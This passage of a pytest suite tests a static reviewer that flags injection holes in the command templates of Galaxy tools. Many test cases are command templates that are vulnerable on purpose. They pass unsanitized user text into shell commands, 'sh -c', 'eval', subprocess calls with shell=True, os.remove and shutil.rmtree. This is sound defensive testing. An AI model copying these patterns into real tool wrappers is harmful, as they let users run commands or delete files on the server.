"""The security review, on small tools written for one behaviour each."""

from __future__ import annotations

import importlib
import os
import types
from collections.abc import Mapping

import pytest
from Cheetah.Template import Template

from galaxy.tool_util.parser.factory import get_tool_source
from galaxy.tool_util.security import (
    Report,
    review_tool_source,
)
from galaxy.tool_util.security.capabilities import (
    _HARMLESS_MODULES,
    _HARMLESS_SUBMODULES,
    CHEETAH_MODULE_GLOBALS,
    root_module,
)
from galaxy.tool_util.security.charsets import (
    DASH_WORD,
    DEFAULT_SANITIZED,
    ESCAPE,
    LEADING_DASH,
    literal_rewrite,
    marks,
    PROBE,
    regex_anchored_start,
    regex_first,
    regex_removed,
    regex_universe,
    regex_word_first,
    TILDE_WORD,
)
from galaxy.tool_util.security.model import build_model
from galaxy.tool_util.security.report import (
    DATASET_CONTENT,
    ELEMENT_IDENTIFIER,
    SourceRef,
)
from galaxy.tool_util.security.template import (
    compile_template,
    compiled_module,
    CompileTimeExecution,
)
from galaxy.tool_util.security.validators import (
    ANY,
    expression_constraint,
)

INPUTS = """
<param name="input" type="data" format="txt"/>
<param name="flat" type="data_collection" collection_type="list"/>
<param name="nested" type="data_collection" collection_type="list:paired"/>
<param name="text" type="text"/>
<param name="word" type="text"><validator type="regex">^[A-Za-z0-9_]+$</validator></param>
<param name="prefix_only" type="text"><validator type="regex">^[A-Za-z0-9_]+</validator></param>
<param name="free" type="text"><sanitizer sanitize="false"/></param>
<param name="no_quote" type="text">
  <sanitizer><valid initial="string.printable"><remove value="&apos;"/></valid></sanitizer>
</param>
<param name="letters" type="text">
  <sanitizer><valid initial="string.ascii_letters"><add value="_"/></valid></sanitizer>
</param>
<param name="no_dash" type="text"><validator type="regex">^[^-].*$</validator></param>
<param name="words" type="text"><validator type="regex">^[A-Za-z0-9_ ]+$</validator></param>
<param name="expr_no_quote" type="text">
  <sanitizer sanitize="false"/><validator type="expression">"'" not in value</validator>
</param>
<param name="expr_alnum" type="text">
  <sanitizer sanitize="false"/><validator type="expression">not value or value.replace(':', '').isalnum()</validator>
</param>
<param name="expr_unknown" type="text">
  <sanitizer sanitize="false"/><validator type="expression">len(value) &lt; 10</validator>
</param>
<param name="dash_words" type="text">
  <validator type="regex">^[A-Za-z0-9_][A-Za-z0-9_-]*( [A-Za-z0-9_][A-Za-z0-9_-]*)*$</validator>
</param>
<param name="dash_anywhere" type="text"><validator type="regex">^[A-Za-z0-9_ -]*$</validator></param>
<param name="sq" type="text">
  <sanitizer><valid initial="string.printable"><remove value="&apos;"/></valid>
  <mapping initial="none"><add source="&apos;" target="&apos;&quot;&apos;&quot;&apos;"/></mapping></sanitizer>
</param>
<param name="no_dq" type="text">
  <sanitizer sanitize="false"/><validator type="regex">^[^"$`]*$</validator>
</param>
<param name="no_expansion" type="text">
  <sanitizer sanitize="false"/><validator type="regex">^[^\\\\$`]*$</validator>
</param>
<section name="opts" title="opts">
  <conditional name="adv">
    <param name="on" type="select"><option value="y">y</option><option value="n">n</option></param>
    <when value="y"><param name="deep" type="data" format="txt"/></when>
    <when value="n"/>
  </conditional>
</section>
<param name="choice" type="select"><option value="a">A</option><option value="b c">B</option></param>
<param name="column" type="data_column" data_ref="input" multiple="true"/>
<param name="secret" type="hidden" value="x"/>
<param name="quotes" type="text">
  <sanitizer><valid initial="string.ascii_letters"><add value="&apos;"/><add value="&quot;"/></valid></sanitizer>
</param>
<param name="count" type="integer" value="1"/>
<repeat name="rows" title="rows"><param name="label" type="text"/></repeat>
<conditional name="mode">
  <param name="kind" type="select"><option value="x">x</option><option value="y">y</option></param>
  <when value="x"><param name="value" type="text"/></when>
  <when value="y"><param name="value" type="integer" value="1"/></when>
</conditional>
"""


def review(
    tmp_path,
    command: str,
    configfiles: str = "",
    extra: str = "",
    tool_attrs: str = "",
    inputs: str = "",
) -> Report:
    path = os.path.join(tmp_path, "tool.xml")
    with open(path, "w") as fh:
        fh.write(f"""<tool id="t" name="t" version="1" profile="24.2" {tool_attrs}>
  <command><![CDATA[{command}]]></command>
  <configfiles>{configfiles}</configfiles>
  <inputs>{inputs or INPUTS}</inputs>
  <outputs><data name="out" format="txt"/></outputs>
  {extra}
</tool>""")
    return review_tool_source(get_tool_source(path))


def rules(report: Report, kind: str = "vulnerability") -> set[tuple[str, str]]:
    return {(f.rule, f.severity) for f in report.findings if f.kind == kind}


@pytest.mark.parametrize(
    "command",
    [
        "tool '$text' \"$text\" '$word' $word '$letters' $letters $count '$choice' '$input' > '$out'",
        # The sanitizer keeps everything but the single quote, and the value sits inside single quotes.
        "tool '$no_quote'",
        # Dataset names go through Galaxy's default sanitizer.
        "tool --title '$input.name' --ext $input.ext",
        # Cleaning with a class that keeps whitespace is enough inside quotes.
        "#import re\n#set $name = re.sub('[^\\s\\w\\-]', '_', str($input.element_identifier))\nln -s '$input' '${name}.txt'",
        "ln -s '$input' '${input.safe_element_identifier}.txt'",
        # A #def that cleans its argument.
        "#import re\n#def clean($v)\n#return re.sub('[^\\w.-]', '_', str($v))\n#end def\ntool '$clean($input.element_identifier)'",
        # shlex.quote makes a value safe as an unquoted word.
        "#import shlex\ntool ${shlex.quote(str($input.element_identifier))}",
        # Each cleaned name gets its own quotes from the separator.
        (
            "#import re\n#set $names = \"' '\".join([re.sub('[^\\w]', '_', str($f.element_identifier)) for $f in $flat])\n"
            "tool -names '$names'"
        ),
        # A commented-out line is not a command.
        "tool ## $text\n",
        "tool '$mode.kind' \\$GALAXY_SLOTS \"\\${TMPDIR:-.}\"",
        # repr() writes the value between quotes of its own.
        'sh -c "tool ${repr(str($text))}"',
        # Bash fails to parse the line at the `(` after an argument.
        "tool --start int($letters) > '$out'",
    ],
)
def test_contained_values_are_not_reported(tmp_path, command):
    # A quoted value may still begin with a dash; that is reported separately, at low severity.
    assert {rule for rule in rules(review(tmp_path, command)) if rule != ("option-injection", "low")} == set()


@pytest.mark.parametrize(
    "command,reported",
    [
        ("tool '$input' '$text'", True),
        ("tool --name '$text'", False),
        ("tool -- '$text'", False),
        ("tool '$letters'", False),
        # echo's options only change how it writes its arguments.
        ("echo -n '$input' '$text'", False),
        ("/bin/echo '$text'", False),
        ("command echo '$text'", False),
        # printf reads options before its format, and -v sets a shell variable; after the format it reads none.
        ("printf -v line '$text'", True),
        ("printf -- '$text'", False),
        ("printf -v line '%s' '$text'", False),
        # Each printf reads its own format.
        ("printf '%s' a; printf '$text'", True),
        # What they write inside a command substitution are the arguments of another command.
        ("tool \"\\$(echo '$text')\"", True),
        ("tool `echo '$text'`", True),
        ("tool \\$(printf '%s' '$text')", True),
        ("tool <(echo '$text')", True),
        # A format that holds a value may itself be an option.
        ("printf \"$input\" '$text'", True),
    ],
)
def test_value_that_can_start_with_a_dash(tmp_path, command, reported):
    assert (("option-injection", "low") in rules(review(tmp_path, command))) is reported


def test_sanitizer_that_writes_a_shell_safe_quote(tmp_path):
    escaping = (
        '<inputs><param name="q" type="text"><sanitizer><valid initial="string.printable">'
        '<remove value="&apos;"/></valid><mapping initial="none"><add source="&apos;" target="&apos;&quot;&apos;&quot;&apos;"/>'
        "</mapping></sanitizer></param></inputs>"
    )
    path = os.path.join(tmp_path, "escaping.xml")
    for command, expected in [("tool --q '$q'", set()), ('tool --q "$q"', {("shell-injection", "high")})]:
        with open(path, "w") as fh:
            fh.write(
                f'<tool id="e" name="e" version="1" profile="24.2"><command><![CDATA[{command}]]></command>{escaping}</tool>'
            )
        assert rules(review_tool_source(get_tool_source(path))) == expected


@pytest.mark.parametrize(
    "command,expected",
    [
        ("ln -s '$input' '$input.element_identifier'", ("shell-injection", "high")),
        ('echo "$nested.name"', ("shell-injection", "high")),
        ("#for $pair in $nested\ncp '$pair.forward' 'out/${pair.name}'\n#end for", ("shell-injection", "high")),
        ('#for $k in $flat.keys()\ntool "$k"\n#end for', ("shell-injection", "high")),
        ("tool $text", ("argument-injection", "medium")),
        ("tool '$free'", ("shell-injection", "high")),
        # repr()'s own quotes end the single quotes around it.
        ("tool '${repr($text.value)}'", ("shell-injection", "high")),
        ("tool $'${repr(str($text))}'", ("argument-injection", "medium")),
        ("tool '${str($text).__repr__()}'", ("argument-injection", "medium")),
        ("sh -c \"tool '${repr(str($text))}'\"", ("nested-interpreter", "medium")),
        ('tool "$no_quote"', ("shell-injection", "high")),
        # .value and string methods return the submitted value, not the sanitized one.
        ("tool '$text.value'", ("shell-injection", "high")),
        ("tool '${text.strip()}'", ("shell-injection", "high")),
        ("#set $alias = $text.value\ntool '$alias'", ("shell-injection", "high")),
        # A regex validator without a final $ does not restrict the tail of the value.
        ("tool '$prefix_only.value'", ("shell-injection", "high")),
        # Iterating a multiple column parameter yields raw values, read one level lower (see test_data_column_params).
        ("#for $c in $column\ntool '$c'\n#end for", ("shell-injection", "medium")),
        # A hidden parameter is whatever the client submits.
        ("tool $secret", ("argument-injection", "medium")),
        ("$text --version", ("command-position", "high")),
        # After an argument, `int(` is a syntax error that only a value with a separator can be read to end.
        ("tool --start int($free) > '$out'", ("command-position", "high")),
        ("tool --start int($no_quote) > '$out'", ("command-position", "high")),
        # At the start of a command, `int(` defines a function whose body the value can be.
        ("int($text) > '$out'", ("command-position", "high")),
        # With extglob on, `@(` starts a pattern.
        ("tool --start @($text) > '$out'", ("command-position", "high")),
        # A coprocess with a subshell body, and a function defined in a case arm.
        ("coproc x($text)", ("command-position", "high")),
        ("case a in a) int($text);; esac", ("command-position", "high")),
        # After `function`, the word is the name of a function the template can call.
        ("function int($text)\nint > '$out'", ("command-position", "high")),
        # Bash reads these `(` too: an array assignment, an extglob pattern, a `[[` regex.
        ("declare -a a=($text) > '$out'", ("command-position", "high")),
        ("tool --start !($text) > '$out'", ("command-position", "high")),
        ("[[ a =~ b($text) ]] > '$out'", ("command-position", "high")),
        ('sh -c "tool $text"', ("nested-interpreter", "medium")),
        ("awk '$1 == \"$no_quote\"' '$input'", ("nested-interpreter", "high")),
        ("python -c 'print($text)'", ("nested-interpreter", "high")),
        # Text in both branches of the conditional is one name: the text branch decides.
        ("tool $mode.value", ("argument-injection", "medium")),
        # The default sanitizer keeps '/', so a quoted value still picks its own path.
        ("tool '$input' > '$text'", ("path-traversal", "medium")),
        # The repr of a Python list brings its own quotes into the single-quoted word.
        (
            "#set $labels = [str($r.label.value) for $r in $rows]\ntool '--labels=${labels}'",
            ("shell-injection", "high"),
        ),
        # A command assembled in a Python string is lexed like template text.
        (
            "#set $cmd = \"ln -s '%s' '%s' &&\" % ($input, $input.element_identifier)\n$cmd true",
            ("shell-injection", "high"),
        ),
        # Either branch of an #if can leave the quote open.
        ("tool #if $count\n'\n#else\n\"\n#end if\n$no_quote", ("shell-injection", "high")),
    ],
)
def test_escaping_values_are_reported(tmp_path, command, expected):
    assert expected in rules(review(tmp_path, command))


def test_newline_after_call_text_can_start_a_command(tmp_path):
    # A value with a newline but none of `;&|` still has a separator after the `(` of an argument.
    inputs = '<param name="p" type="text"><sanitizer sanitize="false"/><validator type="regex">^[a-z ]*\\n[a-z ]*$</validator></param>'
    report = review(tmp_path, "tool --start int($p) > '$out'", inputs=inputs)
    assert ("command-position", "high") in rules(report)


@pytest.mark.parametrize(
    "command",
    [
        "#import os\n$os.remove($text)\ntool",
        "#import shutil\n$shutil.rmtree($text)\ntool",
        "#from os import chdir\n$chdir($text) tool",
        "#import os\n#set $f = $os.makedirs\n$f($text) tool",
        "#import os\n#silent os.replace('fixed', $text)\ntool",
        "#import os\n#silent os.truncate($text, 0)\ntool",
        "#import os\n#silent os.putenv('X', $text)\ntool",
        "#import shutil\n#silent shutil.copy('fixed', $text)\ntool",
        "#from shutil import move\n#silent move('fixed', $text)\ntool",
    ],
)
def test_value_naming_a_file_the_server_changes(tmp_path, command):
    assert ("server-injection", "high") in rules(review(tmp_path, command))


def test_value_reaching_python_that_runs_on_the_server(tmp_path):
    command = "#import subprocess\n#set $first = subprocess.check_output('head -n1 ' + str($text), shell=True)\ntool"
    assert ("server-injection", "critical") in rules(review(tmp_path, command))
    assert ("server-injection", "high") in rules(review(tmp_path, "tool ${open(str($text)).read()}"))


@pytest.mark.parametrize(
    "command,reported",
    [
        # `.unsanitized` of what the user object reaches, also through what one of its methods gives, is that
        # object as it is stored.
        ("tool '${__user__.addresses[0].unsanitized.desc}'", True),
        ("tool '${__user__.all_roles()[0].unsanitized.name}'", True),
        ("tool '${__user__.all_roles()[0].name}'", False),
        # What the template adds to a list of the user object in place is what it reads from it, as it is.
        ("#set $a = $__user__.all_roles()\n#silent $a.append($free)\ntool '${a[-1]}'", True),
        ("#set $a = $__user__.all_roles()\ntool '${a[-1]}'", False),
    ],
)
def test_what_the_user_object_reaches_is_sanitized(tmp_path, command, reported):
    assert (("shell-injection", "high") in rules(review(tmp_path, command))) is reported


def test_file_read_by_the_template_is_user_data(tmp_path):
    # The content of a dataset is the user's, wherever the template got the path from.
    assert ("shell-injection", "high") in rules(review(tmp_path, "tool ${open(str($input)).readline()}"))
    command = "#set $ids = [x.split('\\t')[0] for x in open(str($input)).readlines()]\n#for $f in $ids\nfetch '$f' &&\n#end for\ntrue"
    assert ("shell-injection", "high") in rules(review(tmp_path, command))
    own = "#import os\ntool ${open(os.path.join($__tool_directory__, 'defaults.txt')).read()}"
    assert rules(review(tmp_path, own)) == set()


SPLIT_CONTENT = {("argument-injection", "medium"), ("option-injection", "low")}


@pytest.mark.parametrize(
    "command,expected",
    [
        ("tool `head -n 1 '$input' | cut -f 2` > '$out'", SPLIT_CONTENT),
        ("tool \\$(sort < '$input' | grep -v '^#') > '$out'", SPLIT_CONTENT),
        ("tool \\$(cat '$input' 2> /dev/null) > '$out'", SPLIT_CONTENT),
        # What a command of the list before another writes is output too.
        ("tool \\$(cat '$input'; echo ok) > '$out'", SPLIT_CONTENT),
        ("tool \\$(sort -k 2 '$input') > '$out'", SPLIT_CONTENT),
        ("tool \\$(grep -v '^#' '$input') > '$out'", SPLIT_CONTENT),
        ("tool \\$(grep -e -c '$input') > '$out'", SPLIT_CONTENT),
        ("tool \\$(grep -- -c '$input') > '$out'", SPLIT_CONTENT),
        ("tool \\$(cat '${input.file_name}') > '$out'", SPLIT_CONTENT),
        ("tool \\$(cat '$input.path') > '$out'", SPLIT_CONTENT),
        # Older dash splits an operand of a declaration.
        ("export X=\\$(cat '$input') && tool > '$out'", {("argument-injection", "medium")}),
        # grep's first operand is its pattern; the word names another file.
        ("tool \\$(grep '$input') > '$out'", set()),
        ("tool \\$(cat '$input'.txt) > '$out'", set()),
        # The substitution writes a count, or the content goes to a file.
        ("tool \\$(cat '$input' | wc -l) > '$out'", set()),
        ("tool \\$(cat '$input' | grep -c x) > '$out'", set()),
        ("tool \\$(grep -c x < '$input') > '$out'", set()),
        ("tool \\$(sort -o sorted.txt '$input') > '$out'", set()),
        ("tool \\$(cat '$input' 1> copy.txt) > '$out'", set()),
        ("tool \\$(cat '$input' > copy.txt; echo ok) > '$out'", set()),
        # The shell does not split what it assigns.
        ("x=\\$(cat '$input') && tool > '$out'", set()),
        ("\\$(cat '$input') > '$out'", {("command-position", "high"), ("argument-injection", "medium")}),
    ],
)
def test_dataset_content_a_command_substitution_writes(tmp_path, command, expected):
    assert rules(review(tmp_path, command)) == expected


@pytest.mark.parametrize(
    "command",
    [
        # Cheetah writes `\$` as `$`: the outer shell runs the substitution and writes the content into the
        # program text.
        "sh -c \"tool \\$(cat '$input')\" > '$out'",
        "bash -c \"tool \\$(cat '$input')\" > '$out'",
        "sh -c \"tool `cat '$input'`\" > '$out'",
        "sh -c \"tool \\${x:-\\$(cat '$input')}\" > '$out'",
        # Cheetah's `\\\$` gives the shell `\\$` inside the inner double quotes: the outer shell reads a
        # backslash and still runs `$(`.
        "sh -c \"sh -c \\\"tool \\\\\\$(cat '$input')\\\"\" > '$out'",
        "eval \"tool \\$(cat '$input')\" > '$out'",
        "python -c \"print(\\$(cat '$input'))\" > '$out'",
    ],
)
def test_dataset_content_the_outer_shell_writes_into_program_text_is_code(tmp_path, command):
    assert rules(review(tmp_path, command)) == {("nested-interpreter", "high")}


@pytest.mark.parametrize(
    "command",
    [
        # The outer shell passes the substitution on as text; the nested shell runs it.
        "sh -c \"tool \\\\$(cat '$input')\" > '$out'",
        "bash -c \"tool \\\\$(cat '$input')\" > '$out'",
        "sh -c \"tool \\`cat '$input'\\`\" > '$out'",
        "sh -c 'tool \\$(cat \"$input\")' > '$out'",
        "sh -c $'tool \\$(cat \"$input\")' > '$out'",
        "sh -c 'tool `cat \"$input\"`' > '$out'",
        "eval 'tool \\$(cat \"$input\")' > '$out'",
        # Python reads `$(` as text: no content reaches it.
        "python -c \"print(\\\\$(cat '$input'))\" > '$out'",
    ],
)
def test_dataset_content_a_nested_shell_substitutes_is_not_code(tmp_path, command):
    assert "nested-interpreter" not in {rule for rule, _ in rules(review(tmp_path, command))}


def test_decompressed_dataset_content_is_not_checkable(tmp_path):
    report = review(tmp_path, "tool \\$(zcat '$input') > '$out'")
    assert rules(report) == SPLIT_CONTENT
    assert not any(f.checkable for f in report.findings)


def test_the_strict_check_reads_dataset_content_a_command_substitution_writes(tmp_path):
    # Here the shell keeps it one word, so there is no finding; the strict check still reads it.
    report = review(tmp_path, "tool --name \"\\$(cat '$input')\" > '$out'")
    assert SourceRef(DATASET_CONTENT, param="input") in report.reads["command"]


@pytest.mark.parametrize(
    "command,expected",
    [
        ("tool '$expr_no_quote'", None),
        ("tool $expr_no_quote", ("shell-injection", "high")),
        ("tool $expr_alnum", None),
        # An expression that is not understood constrains nothing.
        ("tool '$expr_unknown'", ("shell-injection", "high")),
        # Only spaces get through, and no word can be an option: a list of plain words.
        ("tool --names $words", ("argument-injection", "low")),
        ("tool --names $text", ("argument-injection", "medium")),
    ],
)
def test_validators_narrow_the_value(tmp_path, command, expected):
    found = {rule for rule in rules(review(tmp_path, command)) if rule[0] != "option-injection"}
    assert found == ({expected} if expected else set())


_WORDS_AND_QUOTES = """<param name="p" type="text"><sanitizer>
  <valid initial="string.ascii_letters"><add value=" "/><add value="&quot;"/></valid>
</sanitizer></param>"""


@pytest.mark.parametrize(
    "command,severity",
    [
        ("tool 'a;b' $p", "low"),
        ('tool $p "\\$HOME" a\\;b', "low"),
        # A quote of the value flips the template text after it: a quoted command character there starts a
        # command.
        ('tool $p "a|b"', "medium"),
        # A backslash inside single quotes escapes nothing.
        ("tool $p 'a\\;b'", "medium"),
        ("tool $p 'a\\$b'", "medium"),
        # Also one a value the template computes writes, whose text the analysis does not know.
        ('#set $sep = ";".strip()\ntool $p "x${sep}"', "medium"),
        ('#set $sep = ";".strip()\ntool "x${sep}" $p', "low"),
        ('tool $p "${input}"', "low"),
        # Written elsewhere in words that can name a file, the same value stays medium.
        ("tool $p && tool ${str($p).replace('a', '/')}", "medium"),
    ],
)
def test_quotes_in_plain_words(tmp_path, command, severity):
    inputs = _WORDS_AND_QUOTES + '<param name="input" type="data" format="txt"/>'
    assert rules(review(tmp_path, command, inputs=inputs)) == {("argument-injection", severity)}


@pytest.mark.parametrize("script,severity", [("echo $p 'a b'", "low"), ("echo $p 'a\nb'", "medium")])
def test_quotes_in_plain_words_before_a_quoted_newline(tmp_path, script, severity):
    # In a script, a newline ends a command.
    configfiles = f'<configfile name="script">{script}</configfile>'
    report = review(tmp_path, "bash '$script'", configfiles=configfiles, inputs=_WORDS_AND_QUOTES)
    assert rules(report) == {("argument-injection", severity)}


@pytest.mark.parametrize(
    "command,reported",
    [
        ("tool '$input' '$no_dash'", False),
        (
            "#import re\n#set $n = re.sub('^-', '_', re.sub('[^\\w.-]', '_', str($input.element_identifier)))\ntool '$n'",
            False,
        ),
        ("#import re\n#set $n = re.sub('^-|[^\\w.-]', '_', str($input.element_identifier))\ntool '$n'", False),
        ("#import re\n#set $n = re.sub('[^\\w.-]', '_', str($input.element_identifier))\ntool '$n'", True),
        # Deleting one leading dash leaves the second one of `--option`.
        (
            "#import re\n#set $n = re.sub('^-', '', re.sub('[^\\w.-]', '_', str($input.element_identifier)))\ntool '$n'",
            True,
        ),
        ("#set $n = str($text).lstrip('-')\ntool '$n'", False),
    ],
)
def test_leading_dash_removed_by_validator_or_cleaning(tmp_path, command, reported):
    assert (("option-injection", "low") in rules(review(tmp_path, command))) is reported


def test_combined_cleaning_pattern_is_cleaning(tmp_path):
    command = "#import re\n#set $n = re.sub('^-|[^\\w.-]', '_', str($input.element_identifier))\ntool '$n' $n"
    assert rules(review(tmp_path, command)) == set()


def test_double_quote_escaped_in_the_template(tmp_path):
    escaped = """#set $t = $%s.replace('"', '\\\\"')\ntool "$t\""""
    # Sound only when the value cannot bring a backslash, a dollar or a backtick of its own.
    assert rules(review(tmp_path, escaped % "no_expansion")) <= {("option-injection", "low")}
    assert ("shell-injection", "high") in rules(review(tmp_path, escaped % "free"))
    # A later replace keeps the escaping unless it can add or take away a double quote or a backslash.
    then = """#set $t = $no_expansion.replace('"', '\\\\"').replace(%s)\ntool "$t\""""
    assert rules(review(tmp_path, then % "\"'\", ''")) <= {("option-injection", "low")}
    assert ("shell-injection", "high") in rules(review(tmp_path, then % "'a', '\\\\\\\\'"))


_ESCAPES_GT = """<param name="p" type="text"><sanitizer>
  <valid initial="string.ascii_letters"><add value=" "/><add value="("/><add value=")"/></valid>
  <mapping initial="none"><add source="&gt;" target="\\&gt;"/><add source="$" target="\\$"/></mapping>
</sanitizer></param>
<param name="q" type="text"><sanitizer><valid initial="string.ascii_letters"><add value="\\"/></valid></sanitizer></param>
<param name="z" type="text"><sanitizer>
  <valid initial="string.digits"/>
  <mapping initial="none"><add source="&gt;" target="\\&gt;"/><add source="z" target="\\"/></mapping>
</sanitizer></param>
<param name="sp" type="text"><sanitizer>
  <valid initial="string.ascii_letters"/>
  <mapping initial="none"><add source=" " target="\\ "/><add source="&gt;" target="\\&gt;"/></mapping>
</sanitizer></param>
<param name="c" type="boolean"/>
<param name="sel" type="select"><option value="\\">backslash</option><option value="x">x</option></param>
<param name="input" type="data" format="txt"/>"""


@pytest.mark.parametrize(
    "command,serious",
    [
        ('tool "$p"', False),
        ("#set $t = str($p).lower().strip()\ntool $t", False),
        ("#set $t = str($p).replace('a', 'b')\ntool $t", False),
        # Taking away the backslash, writing a bare `>` or cutting the value undoes the escape.
        ("#set $t = str($p).replace('\\\\', '')\ntool $t", True),
        ("#set $t = str($p).replace('a', '>')\ntool $t", True),
        ("#set $t = str($p)[1:]\ntool $t", True),
        # So does a backslash of the template's or of another value just before it.
        ('#set $t = "\\\\%s" % $p\ntool $t', True),
        ('#set $t = "\\\\{}".format($p)\ntool $t', True),
        ('#set $t = "\\\\".join([str($p), str($p)])\ntool $t', True),
        ('#set $b = "\\\\"\ntool ${b}${p}', True),
        ('#set $b = "\\\\"\ntool "${b}${p}"', True),
        ("tool ${q}${p}", True),
        # A value the template computes, whose text the analysis does not know, can be a backslash too.
        ('#set $b = "\\\\" if $c else ""\ntool ${b}${p}', True),
        ('#set $b = "\\\\".strip()\ntool "${b}${p}"', True),
        ("#set $b = chr(92)\ntool ${b}${p}", True),
        ('#set $d = {"a": "\\\\"}\ntool ${d["a"]}${p}', True),
        ('#set $b = "\\\\" * 1\ntool ${b}${p}', True),
        ("tool ${sel}${p}", True),
        ("tool ${input}${p}", False),
        # Inside backticks the shell takes the backslash away and reads the text again.
        ('tool "`echo $p`"', True),
        # The sanitizer also writes a backslash of its own, for a letter.
        ("tool $z", True),
        # Stripping a value whose spaces are escaped can leave the backslash of one at its end.
        ("tool $sp", False),
        ("#set $t = str($sp).strip()\ntool $t x", True),
    ],
)
def test_escape_written_by_the_sanitizer(tmp_path, command, serious):
    assert (("shell-injection", "high") in rules(review(tmp_path, command, inputs=_ESCAPES_GT))) is serious


def test_strings_collected_in_a_list_keep_their_quotes(tmp_path):
    # The literal '"' closes the single quotes of echo: the value is inside double quotes, not single ones.
    command = (
        "#set $a = []\n#silent $a.append('x=1')\n#if $no_quote\n"
        """#silent $a.append("t='\\"'" + str($no_quote) + "'\\"'")\n#end if\n"""
        """echo 'get(${",".join($a)})' | tool"""
    )
    assert ("shell-injection", "high") in rules(review(tmp_path, command))
    quoted = "#set $a = []\n#silent $a.append(\"--x '\" + str($text) + \"'\")\ntool ${' '.join($a)}"
    assert {rule for rule in rules(review(tmp_path, quoted)) if rule[0] != "option-injection"} == set()


def test_parameter_named_without_its_conditional(tmp_path):
    report = review(tmp_path, "ln -s '$opts.deep' '$opts.deep.element_identifier'")
    assert ("shell-injection", "high") in rules(report)


def test_file_given_to_awk_is_data_unless_it_is_the_program(tmp_path):
    content = CONFIG.format('<![CDATA[{ print "$text" }]]>')
    assert not any(
        rule == "configfile-injection" and severity != "low"
        for rule, severity in rules(review(tmp_path, "awk '{ print }' '$script'", content))
    )
    assert not any(
        rule == "configfile-injection" and severity != "low"
        for rule, severity in rules(review(tmp_path, "awk '{ print }' < '$script'", content))
    )
    program = CONFIG.format("<![CDATA[{ print $free }]]>")
    assert ("configfile-injection", "high") in rules(review(tmp_path, "awk -f '$script' '$input'", program))


def test_options_sanitize_false_removes_all_sanitization(tmp_path):
    report = review(tmp_path, "tool '$text' '$input.name'", extra='<options sanitize="false"/>')
    assert {f.source for f in report.findings if f.rule == "shell-injection"} == {
        "text param 'text'",
        "name of dataset 'input'",
    }


@pytest.mark.parametrize(
    "command,expected",
    [
        ("#for $r in $rows\ntool '$r.c'\n#end for", set()),
        # The spec cannot run a job with a directory URI: Galaxy checks it against its file sources.
        ('tool "$dir"', {("shell-injection", "high")}),
    ],
)
def test_color_and_directory_uri_params(tmp_path, command, expected):
    inputs = '<param name="col" type="color" value="#000000"/><param name="dir" type="directory_uri"/>'
    inputs += '<repeat name="rows" title="rows"><param name="c" type="color" value="#000000"/></repeat>'
    report = review(tmp_path, command, inputs=inputs)
    assert {rule for rule in rules(report) if rule != ("option-injection", "low")} == expected


_COLUMNS = """<param name="table" type="data" format="tabular"/>
<param name="col" type="data_column" data_ref="table"/>
<param name="cols" type="data_column" data_ref="table" multiple="true"/>
<param name="spaced" type="data_column" data_ref="table" multiple="true" separator=" "/>
<repeat name="rows" title="rows"><param name="c" type="data_column" data_ref="table"/></repeat>
<conditional name="cond">
  <param name="sel" type="select"><option value="a">a</option><option value="b">b</option></param>
  <when value="a"><param name="c" type="data_column" data_ref="table"/></when>
  <when value="b"/>
</conditional>
"""


@pytest.mark.parametrize(
    "command,extra,expected",
    [
        ("tool '$col' > '$out'", "", set()),
        ("tool $col > '$out'", "", {("argument-injection", "low")}),
        ("tool $cols > '$out'", "", {("argument-injection", "low")}),
        ("tool $spaced > '$out'", "", {("argument-injection", "low")}),
        ("tool '$col.value' > '$out'", "", {("shell-injection", "medium")}),
        ("#for $c in $cols\ntool '$c'\n#end for\n> '$out'", "", {("shell-injection", "medium")}),
        ("tool '${','.join($cols.value)}' > '$out'", "", {("shell-injection", "medium")}),
        ("#for $r in $rows\ntool '$r.c.value'\n#end for\n> '$out'", "", {("shell-injection", "medium")}),
        ("tool '$cond.c.value' > '$out'", "", {("shell-injection", "medium")}),
        ("tool \"$col\" > '$out'", '<options sanitize="false"/>', {("shell-injection", "medium")}),
    ],
)
def test_data_column_params(tmp_path, command, extra, expected):
    # Galaxy checks a column against the referenced dataset's columns, but what it can check depends on the
    # datasets of the job: the value is the user's text, one level lower.
    report = review(tmp_path, command, inputs=_COLUMNS, extra=extra)
    assert {rule for rule in rules(report) if rule != ("option-injection", "low")} == expected


_DATASETS = '<param name="input" type="data" format="txt"/><param name="inputs" type="data" multiple="true"/>'


@pytest.mark.parametrize(
    "command,expected",
    [
        # The wrapper's own element identifier is the raw identifier.
        (
            "ln -s '$input._element_identifier' x && cat '$input' > '$out'",
            {("shell-injection", "high"), ("path-traversal", "medium")},
        ),
        # A history import sets the tool version from the archive.
        ("tool $input.tool_version > '$out'", {("argument-injection", "medium")}),
        # serialize() holds the element identifier.
        ("#import json\necho '$json.dumps($input.serialize())' > '$out'", {("shell-injection", "high")}),
        ("tool '${input.serialize()['source_path']}' > '$out'", set()),
        (
            "ln -s '$input' '${input.serialize()['staging_path']}' && cat '$input' > '$out'",
            {("shell-injection", "high")},
        ),
        # The datasets of a group are datasets of the input.
        (
            "#for $d in $inputs.get_datasets_for_group('g')\nln -s '$d' '$d.element_identifier' &&\n#end for\ntrue",
            {("shell-injection", "high"), ("path-traversal", "medium")},
        ),
        # Names a dataset does not have make the template fail.
        ("tool '$input.forward' '$input.tmp' > '$out'", set()),
    ],
)
def test_dataset_members(tmp_path, command, expected):
    report = review(tmp_path, command, inputs=_DATASETS)
    assert rules(report) - {("option-injection", "low")} == expected


def test_the_wrappers_own_element_identifier_is_the_identifier_the_job_check_reads(tmp_path):
    report = review(tmp_path, "ln -s '$input._element_identifier' x && cat '$input' > '$out'", inputs=_DATASETS)
    assert report.findings and all(f.checkable for f in report.findings)
    assert {ref.accessor for f in report.findings for ref in f.refs} == {ELEMENT_IDENTIFIER}


def test_python_built_command_keeps_quoting(tmp_path):
    command = "#set $cmd = \"ln -s '%s' '%s.txt' &&\" % ($input, $letters)\n$cmd true"
    assert rules(review(tmp_path, command)) == set()


CONFIG = '<configfile name="script">{}</configfile>'
FIVE_HELPERS_DEEP = "".join(
    f"#def {name}($v)\n${inner}#slurp\n#end def\n"
    for name, inner in [("a", "b($v)"), ("b", "c($v)"), ("c", "d($v)"), ("d", "e($v)"), ("e", "v")]
)


@pytest.mark.parametrize(
    "command,content,expected",
    [
        # Galaxy's default sanitizer keeps ( ) , and letters: enough to call a function in R or Python.
        ("Rscript '$script'", "x <- $text", {("configfile-injection", "high")}),
        ("python '$script'", "x = '$text.value'", {("configfile-injection", "high")}),
        ("python '$script'", "x = '$text'", set()),
        ("python '$script'", "x = $count\ny = '$letters'", set()),
        # A Python list written into Python code is a correct literal.
